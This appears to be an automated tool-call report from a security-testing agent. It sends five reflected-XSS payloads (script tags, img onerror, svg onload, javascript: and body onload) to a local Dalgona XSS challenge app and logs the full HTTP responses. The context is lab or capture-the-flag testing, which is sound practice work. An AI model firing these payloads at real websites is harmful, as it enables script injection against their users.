# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3
- **Identifier**: xss_payload_reflect_test
- **Call ID**: 3ETQl3WKNGN7Cr6PS9b5BGvNAHU

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32830
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /page?name=<script>alert('XSS')</script>
    /page?name="><img src=x onerror=alert('XSS')>
    /page?name='><svg/onload=alert('XSS')>
    /page?name=javascript:alert('XSS')
    /page?name=<body onload=alert('XSS')>
redirect-times: 0
regexp-match: (alert\(|onerror|javascript:|<img|<svg|<script|XSS)
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [3/5] /page?name='><svg/onload=alert('XSS')> -> Status: 200, Size: 816 bytes
[info] [1/5] /page?name=<script>alert('XSS')</script> -> Status: 200, Size: 816 bytes
[info] [5/5] /page?name=<body onload=alert('XSS')> -> Status: 0, Size: 0 bytes
[info] [2/5] /page?name="><img src=x onerror=alert('XSS')> -> Status: 0, Size: 0 bytes
[info] [4/5] /page?name=javascript:alert('XSS') -> Status: 200, Size: 1017 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Request #3: Found regexp '(alert\(|onerror|javascript:|<img|<svg|<script|XSS)' in response
[info] Request #1: Found regexp '(alert\(|onerror|javascript:|<img|<svg|<script|XSS)' in response
[info] Request #5: Found regexp '(alert\(|onerror|javascript:|<img|<svg|<script|XSS)' in response
[info] Request #5: Found regexp '(alert\(|onerror|javascript:|<img|<svg|<script|XSS)' in response
[info] Request #2: Found regexp '(alert\(|onerror|javascript:|<img|<svg|<script|XSS)' in response
[info] Request #2: Found regexp '(alert\(|onerror|javascript:|<img|<svg|<script|XSS)' in response
[info] Request #2: Found regexp '(alert\(|onerror|javascript:|<img|<svg|<script|XSS)' in response
[info] Request #4: Found regexp '(alert\(|onerror|javascript:|<img|<svg|<script|XSS)' in response
[info] Request #4: Found regexp '(alert\(|onerror|javascript:|<img|<svg|<script|XSS)' in response
[info] Request #4: Found regexp '(alert\(|onerror|javascript:|<img|<svg|<script|XSS)' in response
[info] Request #4: Found regexp '(alert\(|onerror|javascript:|<img|<svg|<script|XSS)' in response
[info] Request #4: Found regexp '(alert\(|onerror|javascript:|<img|<svg|<script|XSS)' in response
[info] Request #4: Found regexp '(alert\(|onerror|javascript:|<img|<svg|<script|XSS)' in response
[info] Request #4: Found regexp '(alert\(|onerror|javascript:|<img|<svg|<script|XSS)' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-782105420.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #3 ---
Path: /page?name='><svg/onload=alert('XSS')>
Status: 200
Size: 816 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 04:03:47 GMT
Content-Length: 816


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class='solution-text'>Sorry, you can't use that tag </div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


Regexp Match [(alert\(|onerror|javascript:|<img|<svg|<script|XSS)]:
  17 |         <div class="widget__content">
  18 |             <div class="box">
  19 |                 <form class="box-form">
  20 >                     <img class="text-img" src="static/img/logo5_white.png">
                            ^~~~~                                                 
  21 |                     <div class='solution-text'>Sorry, you can't use that tag </div>
  22 |                     
  23 |                     <input type=text name=name placeholder="Enter your name..." >>


--- Request #1 ---
Path: /page?name=<script>alert('XSS')</script>
Status: 200
Size: 816 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 04:03:47 GMT
Content-Length: 816


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class='solution-text'>Sorry, you can't use that tag </div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


Regexp Match [(alert\(|onerror|javascript:|<img|<svg|<script|XSS)]:
  17 |         <div class="widget__content">
  18 |             <div class="box">
  19 |                 <form class="box-form">
  20 >                     <img class="text-img" src="static/img/logo5_white.png">
                            ^~~~~                                                 
  21 |                     <div class='solution-text'>Sorry, you can't use that tag </div>
  22 |                     
  23 |                     <input type=text name=name placeholder="Enter your name..." >>


--- Request #5 ---
Path: /page?name=<body onload=alert('XSS')>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;body onload=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Regexp Match [(alert\(|onerror|javascript:|<img|<svg|<script|XSS)]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /page?name=&lt;body onload=alert('XSS')&gt; HTTP/1.1").
                                                                        ^~~~~~~                     
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


Regexp Match [(alert\(|onerror|javascript:|<img|<svg|<script|XSS)]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /page?name=&lt;body onload=alert('XSS')&gt; HTTP/1.1").
                                                                               ^~~~                 
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #2 ---
Path: /page?name="><img src=x onerror=alert('XSS')>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name="&gt;&lt;img src=x onerror=alert(\'XSS\')&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Regexp Match [(alert\(|onerror|javascript:|<img|<svg|<script|XSS)]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ('GET /page?name="&gt;&lt;img src=x onerror=alert(\'XSS\')&gt; HTTP/1.1').
                                                                           ^~~~~~~~                              
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


Regexp Match [(alert\(|onerror|javascript:|<img|<svg|<script|XSS)]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ('GET /page?name="&gt;&lt;img src=x onerror=alert(\'XSS\')&gt; HTTP/1.1').
                                                                                   ^~~~~~~                       
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


Regexp Match [(alert\(|onerror|javascript:|<img|<svg|<script|XSS)]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ('GET /page?name="&gt;&lt;img src=x onerror=alert(\'XSS\')&gt; HTTP/1.1').
                                                                                           ^~~~                  
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #4 ---
Path: /page?name=javascript:alert('XSS')
Status: 200
Size: 1017 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 04:03:49 GMT
Content-Length: 1017


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." > javascript:alert('XSS')>
                </form>
            </div>
        </div>
    </html>


Regexp Match [(alert\(|onerror|javascript:|<img|<svg|<script|XSS)]:
   1 | HTTP/1.0 200 OK
   2 | Content-Type: text/html; charset=utf-8
   3 > X-XSS-Protection: 0
          ^~~~             
   4 | Server: Werkzeug/1.0.1 Python/2.7.18
   5 | Date: Sun, 31 May 2026 04:03:49 GMT
   6 | Content-Length: 1017


Regexp Match [(alert\(|onerror|javascript:|<img|<svg|<script|XSS)]:
  18 |         <div class="widget__content">
  19 |             <div class="box">
  20 |                 <form class="box-form">
  21 >                     <img class="text-img" src="static/img/logo5_white.png">
                            ^~~~~                                                 
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 |                     <input type=text name=name placeholder="Enter your name..." > javascript:alert('XSS')>


Regexp Match [(alert\(|onerror|javascript:|<img|<svg|<script|XSS)]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                       ^~~~~                                                                                                                                                                                                               
  24 |                     <input type=text name=name placeholder="Enter your name..." > javascript:alert('XSS')>
  25 |                 </form>
  26 |             </div>


Regexp Match [(alert\(|onerror|javascript:|<img|<svg|<script|XSS)]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  24 |                     <input type=text name=name placeholder="Enter your name..." > javascript:alert('XSS')>
  25 |                 </form>
  26 |             </div>


Regexp Match [(alert\(|onerror|javascript:|<img|<svg|<script|XSS)]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > javascript:alert('XSS')>
                                                                                          ^~~~~~~~~~~~           
  25 |                 </form>
  26 |             </div>
  27 |         </div>


Regexp Match [(alert\(|onerror|javascript:|<img|<svg|<script|XSS)]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > javascript:alert('XSS')>
                                                                                                     ^~~~~~~     
  25 |                 </form>
  26 |             </div>
  27 |         </div>


Regexp Match [(alert\(|onerror|javascript:|<img|<svg|<script|XSS)]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > javascript:alert('XSS')>
                                                                                                            ^~~~ 
  25 |                 </form>
  26 |             </div>
  27 |         </div>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 3      /page?name='><svg/onload=alert('XSS')>             200      816       
[info] 1      /page?name=<script>alert('XSS')</script>           200      816       
[info] 5      /page?name=<body onload=alert('XSS')>              0        0         
[info] 2      /page?name="><img src=x onerror=alert('XSS')>      0        0         
[info] 4      /page?name=javascript:alert('XSS')                 200      1017      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
